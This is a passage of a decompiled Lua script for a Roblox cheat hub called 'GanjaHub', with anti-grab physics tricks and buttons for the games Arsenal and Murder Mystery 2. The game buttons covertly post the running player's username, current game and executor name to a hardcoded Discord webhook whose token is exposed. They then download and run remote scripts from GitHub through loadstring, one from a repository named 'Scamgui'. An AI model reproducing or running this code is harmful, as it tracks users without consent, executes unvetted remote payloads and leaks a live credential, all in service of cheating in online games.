                                    _BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
                                    _BodyVelocity.Velocity = workspace.CurrentCamera.CFrame.lookVector * u169

                                    _Debris:AddItem(_BodyVelocity, 1)
                                end
                            end
                        end)
                    end
                end)
            end,
        })
        AddSection(v165, {
            'Anti Grab',
        })
        AddButton(v165, {
            Name = 'Anti Grab',
            Callback = function()
                local _LocalPlayer3 = game:GetService('Players').LocalPlayer

                if not _LocalPlayer3.Character then
                    _LocalPlayer3.CharacterAdded:Wait()
                end

                local _CharacterEvents = game:GetService('ReplicatedStorage'):WaitForChild('CharacterEvents')
                local _RunService = game:GetService('RunService')
                local _IsHeld = _LocalPlayer3:WaitForChild('IsHeld')

                _LocalPlayer3:WaitForChild('PlayerScripts')

                local _Struggle = _CharacterEvents:WaitForChild('Struggle')

                workspace.DescendantAdded:Connect(function(p178)
                    if p178:IsA('Explosion') then
                        p178.BlastPressure = 0
                    end
                end)
                _IsHeld.Changed:Connect(function(p179)
                    if p179 == true then
                        local _Character3 = _LocalPlayer3.Character

                        if _IsHeld.Value == true then
                            local u181 = nil

                            u181 = _RunService.RenderStepped:Connect(function()
                                if _IsHeld.Value ~= true then
                                    if _IsHeld.Value == false then
                                        u181:Disconnect()
                                    end
                                else
                                    _Character3.HumanoidRootPart.AssemblyLinearVelocity = Vector3.new()

                                    _Struggle:FireServer(_LocalPlayer3)
                                end
                            end)
                        end
                    end
                end)
                _LocalPlayer3.CharacterAdded:Connect(function(p182)
                    p182:FindFirstChildOfClass('Humanoid').Changed:Connect(function(p183)
                        if p183 == 'Sit' and (Humanoid.Sit == true and (Humanoid.SeatPart == nil or tostring(Humanoid.SeatPart.Parent) ~= 'CreatureBlobman')) and Humanoid.SeatPart == nil then
                            Humanoid:SetStateEnabled(Enum.HumanoidStateType.Jumping, true)

                            Humanoid.Sit = false
                        end
                    end)
                end)
            end,
        })

        local v184 = MakeTab({
            Name = 'credits',
        })

        AddSection(v184, {
            'credits',
        })
        AddButton(v184, {
            Name = 'kronw_ On Discord',
            Callback = function()
                setclipboard('https://discord.com/invite/28jB6MZn')
            end,
        })
        AddButton(v184, {
            Name = 'nonamehas4letter On Discord (he gave script game idea',
            Callback = function()
                setclipboard('https://discord.com/invite/28jB6MZn')
            end,
        })
    end,
})

local v185 = MakeTab({
    Name = 'Arsenal',
})

AddButton(v185, {
    Name = 'GanjaHub Arsenal',
    Callback = function()
        local v186 = is_sirhurt_closure and 'Sirhurt' or (pebc_execute and 'ProtoSmasher' or syn and 'Synapse X') or (secure_load and 'Sentinel' or KRNL_LOADED and 'Krnl' or (SONA_LOADED and 'Sona' or 'love u'))
        local v187 = {
            content = 'Executed GanjaHub on Arsenal',
        }
        local v188 = {}
        local v189 = {
            title = '**Someone Executed GanjaHub Arsenal** in: ' .. game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name .. ' | kronw on top fr',
            description = 'Username: ' .. game.Players.LocalPlayer.Name .. ' fact: **' .. v186 .. '**',
            type = 'rich',
            color = tonumber(7498202),
        }
        local v190 = {
            url = 'http://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&Format=Png&username=' .. tostring(game:GetService('Players').LocalPlayer.Name),
        }

        v189.image = v190

        __set_list(v188, 1, {v189})

        v187.embeds = v188

        local v191 = game:GetService('HttpService'):JSONEncode(v187)

        request = http_request or request or (HttpPost or syn.request)

        request({
            Url = 'https://discord.com/api/webhooks/1202155500826001448/CA0eMooQZoW4TbKKoCnlfPeoHh91RBZ-aIzoGJefcwNihXpotE4SEUqmElCycjZnqsn1',
            Body = v191,
            Method = 'POST',
            Headers = {
                ['content-type'] = 'application/json',
            },
        })
        loadstring(game:HttpGet('https://raw.githubusercontent.com/Krnow1/Duck-scriptz/main/Duckscriptz'))('')
    end,
})

local v192 = MakeTab({
    Name = 'Murder Mystery 2',
})

AddButton(v192, {
    Name = 'GanjaHub Murder Mystery 2',
    Callback = function()
        local v193 = is_sirhurt_closure and 'Sirhurt' or (pebc_execute and 'ProtoSmasher' or syn and 'Synapse X') or (secure_load and 'Sentinel' or KRNL_LOADED and 'Krnl' or (SONA_LOADED and 'Sona' or 'love u'))
        local v194 = {
            content = 'Executed GanjaHub on Murder Mystery 2',
        }
        local v195 = {}
        local v196 = {
            title = '**Someone Executed GanjaHub Murder Mystery 2** in: ' .. game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name .. ' | kronw on top fr',
            description = 'Username: ' .. game.Players.LocalPlayer.Name .. ' fact: **' .. v193 .. '**',
            type = 'rich',
            color = tonumber(7498202),
        }
        local v197 = {
            url = 'http://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&Format=Png&username=' .. tostring(game:GetService('Players').LocalPlayer.Name),
        }

        v196.image = v197

        __set_list(v195, 1, {v196})

        v194.embeds = v195

        local v198 = game:GetService('HttpService'):JSONEncode(v194)

        request = http_request or request or (HttpPost or syn.request)

        request({
            Url = 'https://discord.com/api/webhooks/1202155500826001448/CA0eMooQZoW4TbKKoCnlfPeoHh91RBZ-aIzoGJefcwNihXpotE4SEUqmElCycjZnqsn1',
            Body = v198,
            Method = 'POST',
            Headers = {
                ['content-type'] = 'application/json',
            },
        })
        loadstring(game:HttpGet('https://raw.githubusercontent.com/Krnow1/Scamgui/main/Scamgui'))('')
    end,
})

local v199 = MakeTab({
    Name = 'credits',
})

AddButton(v199, {
    Name = 'kronw_ On Discord (Main Owner)',
    Callback = function()
        setclipboard('https://discord.com/invite/28jB6MZn')
    end,
})
AddButton(v199, {
    Name = 'red9999 (helper)',
    Callback = function()
        setclipboard('https://discord.com/invite/28jB6MZn')
    end,
})
AddButton(v199, {
    Name = 'gabitu4 On Discord (gay)',
    Callback = function()
        setclipboard('https://discord.com/invite/28jB6MZn')
    end,
})
